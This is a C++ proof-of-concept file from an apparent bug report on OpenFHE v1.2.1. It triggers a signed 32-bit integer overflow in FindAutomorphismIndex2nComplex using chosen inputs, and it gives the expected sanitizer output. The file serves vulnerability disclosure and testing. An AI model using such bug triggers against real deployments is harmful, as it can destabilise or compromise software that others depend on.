// PoC for BUG#02 (CVE-2025-28193, OpenFHE v1.2.1)
// Signed integer overflow in modular exponentiation inside
// FindAutomorphismIndex2nComplex (src/core/lib/math/nbtheory2.cpp:267).
//
// Trigger (Table 1 / issue #901): for a negative rotation index i, the
// generator g0 = 5^{-1} mod m can be large, and the loop
//     for (size_t j = 1; j < i_unsigned; j++) { g = (g * g0) % m; }
// evaluates (g * g0) in signed int32_t, overflowing when g * g0 > INT32_MAX
// (Eidolon: 10,125.60s to find). With m = 2^20 and i = -3, g0 = 5^{-1} mod
// 2^20 = 838861 and the second iteration computes 838861 * 838861.
//
// Expected (v1.2.1, -fsanitize=undefined,signed-integer-overflow):
//   runtime error: signed integer overflow: 838861 * 838861 cannot be
//   represented in type 'int32_t' at nbtheory2.cpp:269
//
// Build & run: ../build.sh (see bug_reports/openfhe/poc/build.sh)

#include "math/nbtheory.h"
#include <cstdint>
#include <cstdio>

using namespace lbcrypto;

int main() {
    // volatile so the compiler cannot constant-fold the overflow away before
    // UBSan instruments it.
    volatile int32_t i = -3;
    volatile uint32_t m = 1u << 20;

    // BUG: the (g * g0) product on nbtheory2.cpp:269 overflows int32_t.
    uint32_t index = FindAutomorphismIndex2nComplex(i, m);
    printf("BUG#02 PoC: FindAutomorphismIndex2nComplex(-3, 2^20) = %u\n", index);
    return 0;
}
